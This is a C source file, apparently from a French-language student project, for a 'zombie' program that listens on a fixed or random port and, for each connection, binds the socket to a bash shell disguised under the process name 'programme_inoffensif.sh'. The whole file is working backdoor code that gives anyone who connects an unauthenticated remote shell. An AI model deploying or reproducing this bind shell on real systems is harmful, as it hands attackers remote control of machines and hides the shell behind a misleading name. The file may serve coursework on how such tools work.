#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#include "utils_v2.h"
#include "header.h"

#define BACKLOG 5
#define BUFFER_SIZE 1024

volatile sig_atomic_t end = 0;


void child_handler (void* val_socket) {

    int id_socket = *(int *) val_socket;

    dup2(id_socket,STDIN_FILENO); // Replace the shell's standrd input
    dup2(id_socket,STDOUT_FILENO); // Replace the shell's standrd stdout
    dup2(id_socket,STDERR_FILENO); // Replace the shell's standrd error


    sclose(id_socket);
    sexecl("/bin/bash", "programme_inoffensif.sh", NULL);  
  
}

void endServerHandler(int sig){
    end =1 ;
}

void handle_signal(int sig) {
    printf("Received signal %d\n", sig);
    // Faire quelque chose ici si nécessaire
}

// Init the socket server
int initSocketServer(int port_number) {
    int  server_fd = ssocket();

    int option = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &option, sizeof(int));

    sbind(port_number , server_fd);

    // Listen for incoming connections
    slisten(server_fd, BACKLOG) ;

    printf("zombie tourne sur %d\n", port_number);

    return server_fd;
}

// Get the port number based on the command-line arguments or a random port
int get_port_number(int argc, char *argv[]) {
    int port_number;

    // If a port number is specified as a command-line argument, use that port
    if (argc > 1) {
        port_number = atoi(argv[1]);
    }
    
    // Otherwise, select a random port from the list of 10 ports
    else {
        int index = randomIntBetween(0, PORTS_COUNT-1);
        port_number = PORTS[index];
    }

    return port_number;
}

int main(int argc, char *argv[]) {
    int server_fd,  port_number;
    //int opt = 1;
    char buffer[BUFFER_SIZE] = {0};

    // Get the port number based on the command-line arguments or a random port
    port_number = get_port_number(argc, argv);
    server_fd = initSocketServer(port_number);   

    // Set the socket options
    //if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR | SO_REUSEPORT, &opt, sizeof(opt))) {
    //    perror("setsockopt failed");
    //    exit(EXIT_FAILURE);
    //}

    //signal(SIGINT, handle_signal);

    // Accept incoming connections and process data


    while (1) {

        int new_socket = accept(server_fd, NULL, NULL);

        printf("Received message: %s\n", buffer);


        pid_t childId = fork_and_run1(child_handler, &new_socket);

        printf("tezst \n%d", childId);

        // Send a response to the client
        //send(new_socket, response, strlen(response), 0);

        //char command[2048];

       // Connect the input ,output, and error streams of the shell to the controller program

       //Exampel for usage:

       //char command [256];

       //fgets(command, sizeof(command),stdin);

       //fprintf(shell, "%s",command);
       //fflush(shell);

       //while(fgets(buffer,BUFFER_SIZE,shell) != NULL)
       //{
       //    printf("Shell output: %s",buffer);
       //}

      // close the shell
       //pclose(shell);
    }



    return 0;
}
